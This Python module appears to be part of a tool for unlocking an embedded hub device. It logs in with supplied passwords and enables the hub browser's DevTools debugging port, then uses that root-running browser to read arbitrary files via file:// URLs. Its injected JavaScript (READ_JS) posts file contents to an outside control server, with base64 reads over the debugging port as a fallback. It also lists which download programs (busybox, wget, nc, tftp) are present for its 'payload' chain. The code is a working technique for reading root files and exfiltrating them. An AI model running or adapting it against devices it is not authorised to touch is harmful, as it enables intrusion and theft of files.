"""Read a unit's own files through its browser, with no shell and no root.

For a unit the payload cannot run on. Guessing at why its child processes die,
one guess per round trip with somebody else's hub on the other end, is not a
way to work; this reads the answer off the unit instead.

It rests on one measured fact: `--remote-debugging-port=9222` is the only
switch set that no firmware we have met objects to. With just that, the
browser keeps a live renderer and answers the DevTools protocol. A tab pointed
at a `file://` URL renders the file, and the protocol reads back what it
rendered. The browser runs as root, so that is every file on the unit.

Directories render as a listing, which is how to find a file whose path we are
not sure of - and the first thing worth checking on a unit where every child
process dies is whether the path in `--browser-subprocess-path` exists at all.

Nothing here writes to the unit except the browser's switches, which are put
back, and the three app settings, which are put back with them.
"""
import json
import os
import re
import time
import urllib.request

from . import cli, control, dapi, identify, log, state

PORT = 9222

# What to read on a unit that cannot run the payload, in the order that
# answers the question fastest.
DEFAULT = (
    # First, because it names the switch file's path outright and so answers
    # in one read what a search of the filesystem takes minutes to. Note it
    # only tests the file for existence - to decide whether X starts with a
    # cursor - and the Qt launcher reads the contents; the path is what is
    # wanted here either way.
    "/etc/init.d/vh-gui",
    # The script that actually starts the browser, and the one most likely to
    # differ between firmware generations.
    "/usr/bin/vh-x-session",
    control.FLAG_PATH.rsplit("/", 1)[0] + "/",   # does the switch file exist?
    control.FLAG_PATH,                           # and does it hold what we sent?
    control.CEF_INIT,                            # the other generation of it
    "/usr/dolby/data/",
    # Which of the payload's downloads this unit could even run. The chain
    # names programs; a listing says whether they are there.
    "/bin/",
    "/usr/bin/",
    # glibc names its own version in the file: `libc-2.26.so`. That is what
    # the Python this tool carries depends on - it needs 2.17 - and a unit
    # with no Python of its own is the one that will be running it.
    "/lib/",
    # What the payload's own shell last said, if it ran at all.
    control.ERR_PATH,
)
# Not /proc: its files are zero length and this browser renders nothing for
# them. Measured on K0008009 - /proc/version, /proc/self/cmdline and
# /proc/self/environ all came back empty through a browser that renders
# /bin/ perfectly.

# What the payload's download chain needs one of, and the other ways out.
DOWNLOADERS = ("busybox", "wget", "curl", "python3", "nc", "tftp", "ftpget")


def programs_in_listing(text):
    """The names in a rendered directory listing.

    The browser renders a directory as `Index of /bin/`, a parent link, a
    header row, then one tab-separated row per entry.
    """
    out = set()
    for line in (text or "").splitlines():
        name = line.split("\t", 1)[0].strip()
        if not name or name.startswith(("Index of", "[parent", "Name")):
            continue
        out.add(name.rstrip("/"))
    return out


def downloaders_present(read):
    """Which of the payload's downloads a unit has, out of the listings read."""
    have = {}
    for d in ("/bin/", "/usr/bin/"):
        for name in programs_in_listing(read.get(d)):
            if name in DOWNLOADERS:
                have.setdefault(name, []).append(d + name)
    return have

# How the launcher's init script names the switch file: it tests exactly one
# file for readability, to decide whether X starts with a cursor, and that
# file is the switch file. WAE 72:
#     if [ -r "/usr/dolby/data/poweruser/flag_devtools" ]; then
# WAE 67:
#     if [ -r "/usr/dolby/data/cef_init" ]; then
# The `stop` branch tests /tmp/wale.pid the same way, so the one wanted is
# the one under /usr/dolby.
READABLE_IN_SCRIPT = re.compile(
    r"\[\s*-r\s+[\"']?((?:/[\w.+-]+)+)[\"']?\s*\]")
SWITCH_IN_SCRIPT = re.compile(
    r"['\"\s=]((?:/[\w.+-]+)+)" , re.I)


def targets(host, port=PORT, timeout=8.0):
    with urllib.request.urlopen("http://%s:%d/json/list" % (host, port),
                                timeout=timeout) as f:
        return json.loads(f.read().decode("utf-8", "replace"))


class Cdp:
    """Just enough of the DevTools protocol to navigate and read a page."""

    def __init__(self, ws_url, timeout=15.0):
        rest = ws_url.split("://", 1)[1]
        hostport, _, path = rest.partition("/")
        host, _, port = hostport.partition(":")
        self.ws = dapi._Socket(host, int(port or 80), False, timeout,
                               path="/" + path)
        self.id = 0

    def send(self, method, **params):
        self.id += 1
        self.ws.send(json.dumps({"id": self.id, "method": method,
                                 "params": params}))
        for _ in range(400):
            try:
                msg = json.loads(self.ws.recv())
            except Exception:
                return None
            if msg.get("id") == self.id:
                return msg
        return None

    def read(self, path, settle=1.2):
        self.send("Page.enable")
        self.send("Page.navigate", url="file://" + path)
        time.sleep(settle)
        r = self.send("Runtime.evaluate",
                      expression="document.body ? document.body.innerText : ''",
                      returnByValue=True)
        if not r:
            return None
        return ((r.get("result") or {}).get("result") or {}).get("value")

    def close(self):
        try:
            self.ws.close()
        except Exception:
            pass



def read_now(host, paths, port=PORT, timeout=10.0):
    """Read files through a browser that already has the debugging port open.

    Changes nothing on the unit: no switches, no settings, no shell, nothing
    executed. That is what makes it usable in the middle of a failed run, where
    the payload is still armed and the unit's own /tmp is the only witness to
    what happened.

    Returns {path: text} for whatever could be read; a path that could not be
    read is simply absent.
    """
    pages = []
    for attempt in (0, 1):
        try:
            ts = targets(host, port=port, timeout=timeout)
        except Exception as e:
            log.debug("nothing on tcp/%d: %s" % (port, e))
            return {}
        pages = [t for t in ts if t.get("webSocketDebuggerUrl")]
        if pages or attempt:
            break
        # A browser with nothing open has no renderer to read a file with. One
        # unit was found running its browser with an empty /json/list, so ask
        # for a tab rather than giving up on a port that answers.
        control.spawn_renderer(host, cdp_port=port)
    if not pages:
        log.debug("tcp/%d answers but the browser has no page to read with" % port)
        return {}
    out = {}
    cdp = Cdp(pages[0]["webSocketDebuggerUrl"])
    try:
        for p in paths:
            try:
                out[p] = cdp.read(p)
            except Exception as e:
                log.debug("reading %s: %s" % (p, e))
    finally:
        cdp.close()
    return out


def switch_file_from_script(text):
    """The switch file's path, out of the launcher's own init script.

    The launcher tests the file for readability before putting it on the
    browser's command line, so the script names the path. That is the whole
    question on a unit whose child processes die: this tool writes the file
    where WAE 72 keeps it, and a firmware that keeps it elsewhere is being
    told to run a file that is not there.

    Read from the readability test, not from the file's name. The name is
    no clue at all: WAE 67 calls it `cef_init`, which says nothing about
    switches, devtools or flags - and a filter on those words is what kept
    this from being found on the one unit it was written for.
    """
    text = text or ""
    tested = [m.group(1) for m in READABLE_IN_SCRIPT.finditer(text)]
    for path in tested:
        if path.startswith("/usr/dolby/"):
            return path
    for path in tested:
        # The other readability test in that script is a pid file, which a
        # switch file never is.
        if not path.startswith(("/tmp/", "/var/", "/run/")):
            return path
    wanted = ("flag", "devtools", "cmdline", "switch", "cef", "init")
    for m in SWITCH_IN_SCRIPT.finditer(text):
        path = m.group(1)
        last = path.rsplit("/", 1)[-1].lower()
        if path.startswith("/usr/dolby/") and any(w in last for w in wanted):
            return path
    return None

def remember(host, path):
    """Keep a unit's switch-file path with the rest of what is known of it.

    The same store the unlock reads, so a `peek` or a `probe` that reads
    the path off a unit saves the unlock from finding it the expensive
    way: by arming the wrong file, waiting out the silence and arming
    again. A read-only command is the cheapest place to learn it.
    """
    if not path:
        return
    try:
        st = state.State(os.path.join(state.data_root(), "hubs"), host)
        if st.get("flag_path") != path:
            st.set(flag_path=path)
            log.debug("recorded %s as this unit's switch file" % path)
    except Exception as e:
        log.debug("could not record the switch file's path: %s" % e)


# What a borrowed browser is worth waiting for. The long ladder in `login`
# is built for a command that has nothing else to try: it sits out epsh's
# three minute hold four times over, 645 s, because a person watching has no
# other way in. A run that is already failing has: it can restart the unit,
# and it has another path to arm. So this one is bounded.
BORROW_TRIES = 3
BORROW_BACKOFF = (45, 90)


def _only_debug_port(host, passwords, extra="", quick=False):
    session, _pw = cli.login(
        host, passwords,
        attempts=BORROW_TRIES if quick else None,
        backoff=BORROW_BACKOFF if quick else None)
    try:
        want = control.plain_switches(PORT)
        if extra:
            want = "%s %s" % (want, extra)
        # Measured on both units: this command has taken over 30 s to answer
        # on a busy hub while storing the switches perfectly. The reply is not
        # what proves it worked - the browser opening the port is - but a
        # window that runs out leaves the answer to arrive in the middle of
        # whatever is sent next.
        session.run("devtools set-cmdline-switch %s" % cli.quote_arg(want),
                    total=75, require=False)
        return True
    finally:
        try:
            session.close()
        except Exception:
            pass


# What the page runs to read a file off the unit. The read is one
# XMLHttpRequest - `fetch` will not take a file:// URL - and the bytes are
# kept on the page so they can be handed over either way.
READ_JS = """new Promise(function(res){
 var x=new XMLHttpRequest();
 x.open('GET','file://%(path)s');
 x.responseType='arraybuffer';
 x.onload=function(){
  var n=x.response?x.response.byteLength:0;
  if(!n){res('read nothing');return}
  window.__b=new Uint8Array(x.response);
  window.__c=function(i,m){var s='',b=window.__b.subarray(i,i+m);
   for(var k=0;k<b.length;k+=8192){s+=String.fromCharCode.apply(null,b.subarray(k,k+8192))}
   return btoa(s)};
  var u='http://%(server)s:%(port)d/upload/%(name)s';
  var done=function(w){res('read '+n+' '+w)};
  try{
   fetch(u,{method:'POST',mode:'no-cors',body:x.response})
    .then(function(){done('and posted it')})
    .catch(function(e){done('and the post failed: '+e)});
  }catch(e){done('and the post could not start: '+e)}
 };
 x.onerror=function(){res('could not read it')};
 x.onabort=function(){res('the read was refused')};
 x.send();
})"""

# How much of the file to carry back in one protocol message when the post
# does not arrive. 48 KiB of bytes is 64 KiB of base64, which every websocket
# on these units has carried already.
CHUNK = 49152


def _chunks(cdp, size):
    """Read the bytes the page is holding, over the protocol, in pieces."""
    import base64
    out = b""
    while len(out) < size:
        r = cdp.send("Runtime.evaluate",
                     expression="window.__c(%d,%d)" % (len(out), CHUNK),
                     returnByValue=True)
        val = (((r or {}).get("result") or {}).get("result") or {}).get("value")
        if not val:
            log.warn("the page stopped handing bytes back at %d of %d"
                     % (len(out), size))
            break
        try:
            out += base64.b64decode(val)
        except Exception as e:
            log.warn("could not decode what came back: %s" % e)
            break
    return out


def mangled(path):
    """Did a Windows shell rewrite this Unix path before we saw it?

    Git Bash turns an argument that looks like an absolute Unix path into a
    Windows one, so `/usr/bin/wal-e` arrives as `C:/Program Files/Git/usr/...`
    and the unit is asked for a file it has never heard of. The browser's error
    for that is four words long, so it is worth saying here instead.
    """
    return not path.startswith("/") or ":" in path


# The two binaries that answer everything about a firmware nobody has: the
# browser that reads the switch file, and the program every download in the
# payload goes through.
WORTH_PULLING = ("/usr/bin/wal-e", "/bin/busybox")


def pull_one(cdp, ctl, path, outdir):
    """Copy one file off the unit, on a page and a server already open.

    Returns the local path, or None. The page posts it to the control server
    when the browser allows that, and hands it back over the debugging port
    when it does not.
    """
    import base64   # noqa: F401  (used by _chunks)
    import os
    import time

    name = os.path.basename(path.rstrip("/")) or "root"
    # The page has to be on a file:// origin of its own before it may read
    # another file, and a directory renders.
    cdp.send("Page.enable")
    cdp.send("Page.navigate", url="file://%s/" % os.path.dirname(path))
    time.sleep(1.5)
    before = len(ctl.uploads)
    r = cdp.send("Runtime.evaluate",
                 expression=READ_JS % {"path": path, "name": name,
                                       "server": ctl.advertise,
                                       "port": ctl.port},
                 awaitPromise=True, returnByValue=True)
    said = (((r or {}).get("result") or {}).get("result") or {}).get("value")
    log.info("%s: %s" % (path, said or "no answer"))
    size = 0
    for word in (said or "").split():
        if word.isdigit():
            size = int(word)
            break
    if not size:
        log.warn("%s could not be read on the unit" % path)
        return None
    if "posted it" in (said or ""):
        for _ in range(30):
            if len(ctl.uploads) > before:
                break
            time.sleep(1)
    local = ctl.uploads.get(name)
    if local and os.path.exists(local) and os.path.getsize(local) == size:
        # The server writes an upload into its own directory, which for a
        # `probe` run is a temporary one it deletes on the way out - so the
        # one thing that run exists to bring back would go with it.
        want = os.path.join(outdir, name)
        if os.path.abspath(local) != os.path.abspath(want):
            try:
                import shutil
                shutil.move(local, want)
                local = want
            except OSError as e:
                log.warn("could not move %s to %s: %s" % (local, want, e))
        log.ok("%s is here as %s (%d bytes)" % (path, local, size))
        return local
    log.info("the post did not arrive, so it comes back over the debugging "
             "port instead, %d KiB at a time" % (CHUNK // 1024))
    body = _chunks(cdp, size)
    local = os.path.join(outdir, name)
    with open(local, "wb") as f:
        f.write(body)
    if len(body) == size:
        log.ok("%s is here as %s (%d bytes)" % (path, local, len(body)))
        return local
    log.warn("%s came back short: %d of %d bytes, kept as %s"
             % (path, len(body), size, local))
    return None


def pull(host, passwords, paths, outdir, port=8399):
    """Copy files off a unit through its browser. Returns {path: local file}.

    Needs no root and runs nothing on the unit: the browser already runs as
    root, and `--allow-file-access-from-files` is what lets a page on it read
    the rest of the filesystem. The switches are put back afterwards.
    """
    import os
    import time

    got = {}
    try:
        os.makedirs(outdir, exist_ok=True)
    except OSError as e:
        log.fail("cannot write to %s: %s" % (outdir, e))
        return got
    for path in paths:
        if mangled(path):
            log.fail("%s is not a path on the unit. A Windows shell rewrites "
                     "one that starts with a slash; run this with "
                     "MSYS_NO_PATHCONV=1, or from PowerShell or cmd" % path)
            return got
    log.step("copying files off this unit through its own browser")
    log.info("this needs no root and executes nothing on the unit; it sets "
             "the browser's switches and puts them back")
    if not _only_debug_port(host, passwords, control.FILE_ACCESS):
        log.fail("could not set the browser's switches")
        return got
    was = _draw(host)
    try:
        with control.Control(host, port=port, servedir=outdir,
                             uploaddir=outdir) as ctl:
            pages = []
            for n in range(60):
                time.sleep(5)
                try:
                    pages = [t for t in targets(host)
                             if t.get("webSocketDebuggerUrl")]
                except Exception as e:
                    log.debug("tcp/%d: %s" % (PORT, e))
                if pages:
                    break
                if n % 6 == 5:
                    control.spawn_renderer(host, cdp_port=PORT)
            if not pages:
                log.fail("the browser never gave us a page to read with")
                return got
            # A long timeout on purpose: the page reads the file and posts it
            # before it answers, and a megabyte off a slow unit takes longer
            # than a page load.
            cdp = Cdp(pages[0]["webSocketDebuggerUrl"], timeout=90.0)
            try:
                for path in paths:
                    local = pull_one(cdp, ctl, path, outdir)
                    if local:
                        got[path] = local
            finally:
                try:
                    cdp.close()
                except Exception:
                    pass
    finally:
        _put_back(host, passwords, was,
                  quick=dapi.reachable(host, timeout=3.0))
    return got


# The hub refuses a URL that is not well formed, and `about:blank` is not. Its
# own login page is served on every unit of both firmware generations, needs
# nothing of ours running, and gives the browser a real page - which is all
# this needs, because a page means a renderer and a renderer means a target to
# drive.
# Tried in order. The hub refuses a URL it does not consider well formed, and
# which it accepts differs between firmware, so this does not rest on one.
DRAW_URLS = ("about:blank", "http://127.0.0.1/", "http://127.0.0.1:8080/")


def ours(value):
    """Is this app URL one this tool left behind rather than the unit's own?"""
    text = str(value or "")
    if not text:
        return False
    return text in DRAW_URLS or "/oob" in text or "about:blank" in text


def _draw(host, urls=DRAW_URLS):
    st = state.State(os.path.join(state.data_root(), "hubs"), host)
    # What this unit had before any run of ours. Kept in its state file,
    # because a run that dies between setting and restoring would otherwise
    # leave the next run recording our own URL as the unit's.
    was = dict(st.get("peek_was") or {})
    try:
        chan = dapi.Session(host, timeout=25.0)
    except Exception as e:
        log.debug("no control channel to point the app with: %s" % e)
        return was
    try:
        for name in ("Device.SetupCompleted", "Dvms.HubApp.Url",
                     "Dvms.HubApp.OobUrl"):
            if name in was:
                continue
            try:
                now = chan.value(name)
            except Exception:
                continue
            if name != "Device.SetupCompleted" and ours(now):
                log.debug("%s is already %r, which an earlier run of ours left; "
                          "not recording it as this unit's own" % (name, now))
                continue
            was[name] = now
        st.set(peek_was=was)
        try:
            chan.set_value("Device.SetupCompleted", True)
        except Exception as e:
            log.debug("Device.SetupCompleted: %s" % e)
        for url in urls:
            kept = False
            for name in ("Dvms.HubApp.Url", "Dvms.HubApp.OobUrl"):
                try:
                    chan.set_value(name, url)
                    kept = True
                except Exception as e:
                    log.debug("%s = %r: %s" % (name, url, e))
            if kept:
                log.info("pointed its app at %s" % url)
                break
        # Only when there is no browser to take the URL. The outgoing one
        # holds tcp/9222 until it exits and the incoming one cannot bind it,
        # so a restart asked for while the launcher is already restarting it -
        # which is what logging into the CLI makes it do - leaves the live
        # browser with no debugging port at all, and the read then waits out
        # its whole patience for a page.
        if control.browser_answers(host, PORT):
            log.debug("a browser already answers on the debugging port, so it "
                      "is left alone to take the URL")
        else:
            try:
                chan.call("appManager", "restartWale")
            except Exception as e:
                log.debug("appManager.restartWale: %s" % e)
    finally:
        chan.close()
    return was


# How long to keep trying to clear the switches. epsh holds a session for
# about three minutes after the one this command used to set them, so a read
# that finishes quickly has to wait the hold out rather than give up.
CLEAR_TRIES = 5
CLEAR_GAP = 45


def _put_back(host, passwords, was, quick=False):
    """Undo everything this command changed, and say what would not undo."""
    import time

    log.step("putting this unit back")
    cleared = False
    # Five attempts with a 45 s gap after each, every one its own login
    # ladder, is twenty minutes - which is fine for a command a person is
    # watching and is not fine in the middle of a run that has already failed
    # and can restart the unit to clear what the waiting is for.
    tries = 2 if quick else CLEAR_TRIES
    for n in range(tries):
        try:
            session, _pw = cli.login(
                host, passwords,
                attempts=BORROW_TRIES if quick else None,
                backoff=BORROW_BACKOFF if quick else None)
            try:
                session.run("devtools set-cmdline-switch %s"
                            % cli.quote_arg(control.CLEAR),
                            total=20, require=False)
                cleared = True
                back = (session.run("devtools show-cmdline-switch",
                                    total=20, require=False) or "").strip()
                left = back.split(":", 1)[-1].strip()
                if left:
                    log.info("the browser's switches are cleared; its CLI now "
                             "shows %r" % left[:60])
                else:
                    log.info("the browser's switches are cleared")
            finally:
                try:
                    session.close()
                except Exception:
                    pass
        except Exception as e:
            log.debug("clearing the switches (%d of %d): %s"
                      % (n + 1, tries, str(e)[:120]))
        if cleared:
            break
        if n + 1 < tries:
            log.info("the hub is still holding the session this command used; "
                     "waiting %ds for it to expire" % CLEAR_GAP)
            time.sleep(CLEAR_GAP)
    if not cleared:
        log.warn("could not clear the browser's switches: this unit is left "
                 "with its debugging port open and a page able to read its "
                 "own files. Any later run of any command clears it, and so "
                 "does `devtools clr-cmdline-switch` on its CLI")
    if not was:
        return
    try:
        chan = dapi.Session(host, timeout=25.0)
        try:
            for name, value in was.items():
                chan.set_value(name, "" if value is None else value)
            log.info("the app settings are back to what they were")
            state.State(os.path.join(state.data_root(), "hubs"), host).set(peek_was={})
        finally:
            chan.close()
    except Exception as e:
        log.warn("could not put the app settings back (%s); this unit is left "
                 "pointed at a page of ours, which `unlock` or `probe` will "
                 "put right" % str(e)[:120])


def run(host, passwords, paths=None, cmdline=True, find=True, quick=False):
    """Read what a unit says about itself. Returns {path: text}."""
    paths = list(paths or DEFAULT)
    log.step("reading this unit's own files through its browser")
    log.info("this needs no root and runs nothing on the unit; it sets the "
             "browser's switches to the debugging port alone and puts them back")
    if not _only_debug_port(host, passwords, quick=quick):
        log.fail("could not set the browser's switches")
        return None
    was = _draw(host)
    pages = []
    try:
        # The port opening and a page existing are two different waits, and
        # saying which one never happened is the difference between "the
        # switch did not take" and "the browser has nothing open".
        opened = False
        stale = 0
        kicked = False
        # Bounded by the clock as well as by the count: each ask for a tab
        # can sit out its own timeout, and 60 rounds of that was eleven
        # minutes on a unit whose browser was never going to answer.
        end = time.time() + 300
        for n in range(60):
            if time.time() > end:
                log.warn("its browser never gave us a page in 300s")
                break
            time.sleep(5)
            if not opened:
                # What answers, not what is listening: a browser on its way
                # out holds the socket while the live one has no debugging
                # port, and a plain connect cannot tell those apart.
                opened = bool(control.browser_answers(host, PORT))
                if opened:
                    log.ok("its browser answers on the debugging port after "
                           "%ds" % ((n + 1) * 5))
                elif identify.tcp_open(host, PORT, 2.0):
                    stale += 5
                    if stale == 20:
                        log.info("tcp/%d is open and nothing answers on it, "
                                 "which is a browser going down still holding "
                                 "the socket" % PORT)
                    if stale >= 45 and not kicked:
                        kicked = True
                        log.info("asking the launcher for one more browser, "
                                 "now that the one holding the port has had "
                                 "time to go")
                        try:
                            with dapi.Dapi(host, timeout=15.0) as d:
                                d.call("appManager", "restartWale")
                        except Exception as e:
                            log.debug("appManager.restartWale: %s" % e)
            if not opened:
                continue
            try:
                ts = targets(host)
            except Exception:
                ts = []
            pages = [t for t in ts if t.get("webSocketDebuggerUrl")]
            if pages:
                log.ok("the browser has %d targets to read files with" % len(ts))
                break
            if n % 6 == 5:
                # no page of its own, so ask for one
                try:
                    urllib.request.urlopen(
                        "http://%s:%d/json/new?about:blank" % (host, PORT),
                        timeout=5).read()
                    log.debug("asked the browser to open a tab")
                except Exception as e:
                    log.debug("/json/new: %s" % e)
        if not pages:
            if opened:
                log.fail("its debugging port is open but the browser has no "
                         "page, so there is no renderer to read files with")
            else:
                log.fail("the browser never opened tcp/%d, so the switches "
                         "this set were not applied" % PORT)
            return None
        got = {}
        cdp = Cdp(pages[0]["webSocketDebuggerUrl"])
        try:
            for p in paths:
                try:
                    text = cdp.read(p)
                except Exception as e:
                    log.warn("could not read %s: %s" % (p, e))
                    continue
                got[p] = text
                log.step(p)
                lines = (text or "(nothing)").splitlines()
                # Scripts are the point of this; a listing rarely is.
                cap = 200 if p.endswith(("-session", "vh-gui", ".sh")) else 40
                for line in lines[:cap]:
                    log.info("    %s" % line[:200])
                if len(lines) > cap:
                    log.info("    ... %d more lines" % (len(lines) - cap))
            named = switch_file_from_script(got.get("/etc/init.d/vh-gui") or "")
            if named:
                got["switch_file"] = named
                remember(host, named)
                log.ok("this unit's switch file is %s" % named)
                if named in control.FLAG_PATHS:
                    log.info("which is one of the two this tool knows, and it "
                             "is now recorded for this unit - an unlock reads "
                             "it from here and needs no --flag-path")
                else:
                    log.warn("that is a path this tool has not seen before; it "
                             "is recorded for this unit, and `--flag-path %s` "
                             "forces it" % named)
            elif find:
                try:
                    got["switch_file"] = find_switch_file(host, passwords, cdp=cdp)
                except Exception as e:
                    log.warn("the search for the switch file stopped: %s" % e)
            say_downloaders(got)
            if cmdline:
                log.step("what its browser was started with")
                argv, why = control.browser_argv(host, PORT)
                if argv:
                    got["cmdline"] = " ".join(argv)
                    log.info("%d arguments:" % len(argv))
                    for a in argv:
                        log.info("    %s" % a[:200])
                else:
                    log.warn("the browser would not say: %s" % why)
        finally:
            try:
                cdp.close()
            except Exception:
                pass
        return got
    finally:
        _put_back(host, passwords, was, quick=quick)

def say_findings(got):
    """Say what a read of a unit's own files means. Returns its switch file.

    The two questions that follow a run where nothing came back, both of them
    answers rather than inferences: a firmware that keeps its switch file
    somewhere else is being told to run a file that is not there, and a unit
    with none of the chain's programs cannot download whatever else is right.
    """
    if not got:
        return None
    named = switch_file_from_script(got.get("/etc/init.d/vh-gui") or "")
    if named:
        if named == control.FLAG_PATH:
            log.ok("its own launcher names the switch file %s, which is where "
                   "this tool writes it" % named)
        else:
            log.warn("its own launcher names the switch file %s, NOT the %s "
                     "this tool writes - so the payload was handing its shell "
                     "a script that is not there" % (named, control.FLAG_PATH))
            log.info("that is the whole fix on this unit: it is used from "
                     "here on, and `--flag-path %s` forces it" % named)
    for path in control.FLAG_PATHS:
        held = got.get(path)
        if held is None:
            continue
        held = held.strip()
        log.info("%s holds %d characters%s"
                 % (path, len(held),
                    "" if held else " - it is empty or not there"))
    say_downloaders(got)
    return named


def glibc_version(got):
    """This unit's glibc, out of the name of its own library file. None if the
    listing was not read.

    It decides whether the Python this tool carries will run here at all: that
    build needs 2.17, and the firmware that needs a Python of ours is also the
    oldest one there is.
    """
    found = re.findall(r"libc-(\d+)\.(\d+)", got.get("/lib/") or "")
    if not found:
        return None
    return max((int(a), int(b)) for a, b in found)


def say_downloaders(got):
    """Say which of the payload's downloads this unit could run."""
    ver = glibc_version(got)
    if ver:
        log.info("its glibc is %d.%d, and the Python this tool carries needs "
                 "2.17%s" % (ver[0], ver[1],
                             "" if ver >= (2, 17) else " - which this is NOT"))
    if not any(got.get(d) for d in ("/bin/", "/usr/bin/")):
        return
    have = downloaders_present(got)
    log.step("what this unit could download with")
    for name in DOWNLOADERS:
        where = have.get(name)
        log.info("    %-8s %s" % (name, ", ".join(where) if where else "not there"))
    if "busybox" not in have and "wget" not in have:
        log.warn("neither busybox nor wget is on this unit, so the payload's "
                 "chain has nothing to download with. `--fetch devtcp` needs "
                 "no program at all and is the one to use here")
    elif "busybox" in have and "/bin/busybox" not in have["busybox"]:
        log.info("busybox is not in /bin on this unit, which the chain also "
                 "tries by absolute path")


# Where a switch file might live. The first is where WAE 72 keeps it; the rest
# are the places a build that moved it would plausibly have put it.
CANDIDATE_DIRS = (
    "/usr/dolby/data/poweruser/",
    "/usr/dolby/data/",
    "/usr/dolby/sdata/",
    "/usr/dolby/data/etc/",
    "/tmp/",
    "/var/volatile/tmp/",
)


LIKELY = ("flag", "switch", "cmdline", "cef", "init", "param", "devtools")


def _size_of(text):
    """The size column of a rendered listing, in bytes. None if it is not one."""
    m = re.match(r"\s*([\d.]+)\s*([kMG]?)B\s*$", text or "")
    if not m:
        return None
    return float(m.group(1)) * {"": 1, "k": 1e3, "M": 1e6, "G": 1e9}[m.group(2)]


def worth_reading(lines, cap=8192):
    """The files in a rendered directory listing, likeliest first.

    The name is not filtered. WAE 67 calls its switch file `cef_init`, and
    a filter on the words that describe a switch file is what hid it. A
    likely name is read first and the rest are still read; a directory and
    anything too big to be a switch file are skipped.
    """
    out = []
    for line in lines:
        parts = line.split(chr(9)) if chr(9) in line else line.split()
        name = (parts[0] if parts else "").strip()
        if not name or name in (".", "..") or name.endswith("/"):
            continue
        if name.startswith(("Name", "Index", "[parent", "$i18n")):
            continue
        size = _size_of(parts[1] if len(parts) > 1 else "")
        if size is not None and size > cap:
            continue
        if name not in out:
            out.append(name)
    likely = [n for n in out if any(w in n.lower() for w in LIKELY)]
    return likely + [n for n in out if n not in likely]


def find_switch_file(host, passwords, cdp=None):
    """Where this unit stores `devtools set-cmdline-switch`. None if not found.

    Stores a marker only it would contain, then looks for a file containing it.
    A directory listing renders as text in the browser, so this walks the
    likely directories rather than guessing one path and believing it.
    """
    import uuid
    mark = "dvhfind%s" % uuid.uuid4().hex[:10]
    log.step("finding where this unit keeps its switch file")
    try:
        # Bounded: the unit answering its control channel can be restarted,
        # which clears a wedged shell quicker than epsh's own hold expires.
        quick = dapi.reachable(host, timeout=3.0)
        session, _pw = cli.login(host, passwords,
                                 attempts=BORROW_TRIES if quick else None,
                                 backoff=BORROW_BACKOFF if quick else None)
        try:
            session.run("devtools set-cmdline-switch %s"
                        % cli.quote_arg("%s --%s" % (control.plain_switches(PORT), mark)),
                        total=30, require=False)
        finally:
            try:
                session.close()
            except Exception:
                pass
    except Exception as e:
        log.warn("could not store a marker through the CLI: %s" % e)
        return None

    close_after = cdp is None
    if cdp is None:
        try:
            pages = [t for t in targets(host) if t.get("webSocketDebuggerUrl")]
        except Exception as e:
            log.warn("the browser is not answering on tcp/%d: %s" % (PORT, e))
            return None
        if not pages:
            log.warn("the browser has no page to read files with")
            return None
        cdp = Cdp(pages[0]["webSocketDebuggerUrl"])
    try:
        for d in CANDIDATE_DIRS:
            listing = cdp.read(d, settle=0.9) or ""
            if not listing.strip():
                continue
            names = [n.strip() for n in listing.splitlines() if n.strip()]
            log.debug("%s holds %d entries" % (d, len(names)))
            for n in worth_reading(names):
                path = d + n
                body = cdp.read(path, settle=0.7) or ""
                if mark in body:
                    log.ok("this unit keeps its switch file at %s" % path)
                    return path
                log.debug("%s does not hold the marker" % path)
        log.warn("no file under %d likely directories held the marker"
                 % len(CANDIDATE_DIRS))
        log.info("the switch file is somewhere else, or the CLI stores it "
                 "without writing a file at all")
        return None
    finally:
        if close_after:
            cdp.close()
